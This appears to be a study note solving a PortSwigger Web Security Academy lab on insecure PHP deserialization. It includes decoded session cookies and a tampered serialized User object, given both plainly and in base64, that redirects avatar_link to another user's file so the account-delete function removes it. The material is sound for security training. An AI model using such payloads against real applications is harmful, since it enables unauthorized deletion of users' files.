---
title: "Exploiting Application Functionality | PortSwigger"
description: >-
  Exploiting Application Functionality notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: box-open
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Exploiting Application Functionality

### Using Application Functionality to Exploit Insecure Deserialization

{% embed URL="https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-using-application-functionality-to-exploit-insecure-deserialization" %}

This lab uses a session mechanism based on **serialization**. /
An application functionality invokes a **hazardous method** from data contained in a user-controlled serialized object.

Modify the serialized object in the session cookie to cause the **`morale.txt`** file to be deleted from the personal directory of **Carlos**.

**Comptes disponibles**

* Main user account: `wiener:peter`
* Emergency account: `gregg:rosebud`

<figure><img src="../../.gitbook/assets/{7C4C50B9-9C5F-4747-B36B-3F67703A0797}.png" alt=""><figcaption></figcaption></figure>

**Analysis of session cookies**

After authentication, the session is stored in a cookie containing a serialized PHP object of type `User`.

**Wiener cookie (after decoding)**:

{% code overflow="wrap" %}
```json
O:4:"User":3:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"ftqcpwp5pletd4pz6qoblbohxt2by9zk";s:11:"avatar_link";s:19:"users/wiener/avatar";}
```
{% endcode %}

**Gregg cookie (after decoding)**:

{% code overflow="wrap" %}
```json
O:4:"User":3:{s:8:"username";s:5:"gregg";s:12:"access_token";s:32:"xwtc1qpfy2h62e8xeokonwug6zpf6fxq";s:11:"avatar_link";s:18:"users/gregg/avatar";}
```
{% endcode %}

It is noted that the **`avatar_link`** property is used by the application in certain actions.

**Operationable functionality**

When the user clicks **Delete account**, a query is sent to:

```http
/my-account/delete
```

This feature processes the value of `avatar_link` and triggers an operation on the file pointed by this field, without sufficient validation.

{% code overflow="wrap" %}
```json
O:4:"User":3:{s:8:"username";s:5:"gregg";s:12:"access_token";s:32:"xwtc1qpfy2h62e8xeokonwug6zpf6fxq";s:11:"avatar_link";s:23:"/home/carlos/morale.txt";}
```
{% endcode %}

**Exploitation**

The idea is to **replace the value of `avatar_link`** with an arbitrary path leading to the file to be deleted.

**Amended serialized purpose**:

```
Tzo0OiJVc2VyIjozOntzOjg6InVzZXJuYW1lIjtzOjU6ImdyZWdnIjtzOjEyOiJhY2Nlc3NfdG9rZW4iO3M6MzI6Inh3dGMxcXBmeTJoNjJlOHhlb2tvbnd1ZzZ6cGY2ZnhxIjtzOjExOiJhdmF0YXJfbGluayI7czoyMzoiL2hvbWUvY2FybG9zL21vcmFsZS50eHQiO30=
```

After sending the request to `/my-account/delete`, the server answers:

<figure><img src="../../.gitbook/assets/{8121B6DC-62C2-4E97-8461-768B8E63AF9A}.png" alt=""><figcaption></figcaption></figure>
